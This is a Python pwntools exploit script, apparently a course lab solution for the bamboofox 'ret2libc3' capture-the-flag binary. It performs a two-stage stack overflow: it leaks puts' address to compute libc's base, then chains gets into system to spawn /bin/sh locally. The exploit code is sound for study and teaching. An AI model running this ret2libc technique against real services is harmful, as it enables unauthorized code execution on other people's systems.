#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验2A-6 ret2libc3（bamboofox）—— 主解法：泄露 + 已知 libc 偏移
思路：开 NX，程序里既无 system 也无 "/bin/sh"，但动态链接的 libc 里都有。
     两次劫持控制流：
       第1次：溢出 -> puts@plt(puts@got) -> 返回 main，
              泄露 puts 的运行时地址。本地实验靶机即本机，其 libc 已知
              (/lib32/libc.so.6, glibc 2.35)，故
              libc_base = puts_addr - libc.symbols['puts']，
              system   = libc_base + libc.symbols['system']。
       第2次：溢出 -> gets@plt(buf2) -> system(buf2)，
              利用 cdecl 栈传参的天然弹栈省去 pop gadget（课件覆盖方案2），
              第二行输入 "/bin/sh" 由 gets 写入 buf2。
关键坑：main 用 and esp,-16 对齐栈帧，ret 回 main 后栈对齐改变，
        第1轮偏移 112、第2轮偏移 104（gdb 实测 + 推导，见报告）。
远程未知 libc 场景见 exp_dynelf.py（DynELF 任意地址读原语）。
"""
from pwn import *

context(arch='i386', os='linux', log_level='info')

BIN  = './ret2libc3'
elf  = ELF(BIN)
libc = ELF('/lib32/libc.so.6')        # 靶机(本机)实际加载的 32 位 libc
io   = process(BIN)

puts_plt = elf.plt['puts']            # 0x8048460
gets_plt = elf.plt['gets']            # 0x8048440
main     = elf.symbols['main']        # 0x8048618
buf2     = 0x804a080
PROMPT   = b'Can you find it !?'
BANNER   = b'No surprise anymore'

# ---- 第1次劫持：泄露 puts 运行时地址（第1轮偏移 112）----
io.recvuntil(PROMPT)
io.sendline(flat([b'A' * 112, puts_plt, main, elf.got['puts']]))
raw = io.recvuntil(BANNER, drop=True)         # puts 输出 + 结尾换行
puts_addr = u32(raw[:4])
libc_base = puts_addr - libc.symbols['puts']
system    = libc_base + libc.symbols['system']
log.info(f'puts @ {hex(puts_addr)}')
log.success(f'libc base = {hex(libc_base)}, system = {hex(system)}')

# ---- 第2次劫持：gets(buf2) 后天然 ret 进 system(buf2)（第2轮偏移 104）----
io.recvuntil(PROMPT)
io.sendline(flat([b'A' * 104, gets_plt, system, buf2, buf2]))
io.sendline(b'/bin/sh')

io.sendline(b'echo RET2LIBC3_PWNED; id')
_out = io.recvuntil(b'groups', timeout=5)
try:
    _out += io.recv(timeout=0.5)
except Exception:
    pass
import sys as _s; _s.stdout.write(_out.decode('utf-8','replace')); _s.stdout.flush()
log.success('ret2libc3: shell obtained!')
io.sendline(b'exit')
io.wait()